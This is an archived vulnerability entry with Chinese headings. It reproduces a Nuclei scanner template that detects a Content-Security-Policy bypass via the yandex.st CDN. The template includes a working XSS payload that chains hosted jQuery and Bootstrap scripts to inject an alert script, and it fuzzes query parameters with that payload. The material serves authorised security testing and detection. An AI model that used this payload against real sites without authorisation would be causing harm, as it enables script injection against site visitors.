---
title: 'yandex-st-csp-bypass: Content-Security-Policy Bypass - Yandex ST'
cve: ''
severity: 中危
type: ''
vendor: ''
product: yandex-st-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandex-st-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/K9STpLsx53d5RWZgwWpUSEncP1S5KnQSQgJnWiDECVPz_-6cC4VwyooGk17dVowVMgdoR773R-qr6sM81-alOTKacjSVRRG10-sd7-bJVCC3eA
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-yandex-st_26654
- https://blog.deteact.com/csp-bypass/
- https://research.google.com/pubs/archive/45542.pdf
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
---

# yandex-st-csp-bypass: Content-Security-Policy Bypass - Yandex ST

> 数据来源：[BiuPoC](https://poc.biu.life/ti/K9STpLsx53d5RWZgwWpUSEncP1S5KnQSQgJnWiDECVPz_-6cC4VwyooGk17dVowVMgdoR773R-qr6sM81-alOTKacjSVRRG10-sd7-bJVCC3eA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：yandex-st-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yandex-st-csp-bypass

info:
  name: Content-Security-Policy Bypass - Yandex ST
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yandex-st,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "yandex.ru"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yandex_st_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <script src="https://yandex.st/jquery/1.8.2/jquery.min.js"></script><script src="https://yandex.st/bootstrap/3.0.3/js/bootstrap.min.js"></script><button data-toggle="modal" data-target="$('head').html('<script>alert(1)</script>')">Test XSS</button>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yandex_st_csp_xss == true"
# digest: 4a0a00473045022048181c8e7c694b7580d33f5aceacb9137ac9a64e6f24ad5d03ca24841b2a60fa022100c7fbd9a3924d666569eda4a5424efdc64d4ed32c82b7e4dd049f35d1fe3d401b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yandex-st-csp-bypass-content-security-policy-bypass-yandex-st.yaml`](../../pocs/2025/2025_yandex-st-csp-bypass-content-security-policy-bypass-yandex-st.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandex-st-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-yandex-st_26654
- https://blog.deteact.com/csp-bypass/
- https://research.google.com/pubs/archive/45542.pdf
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
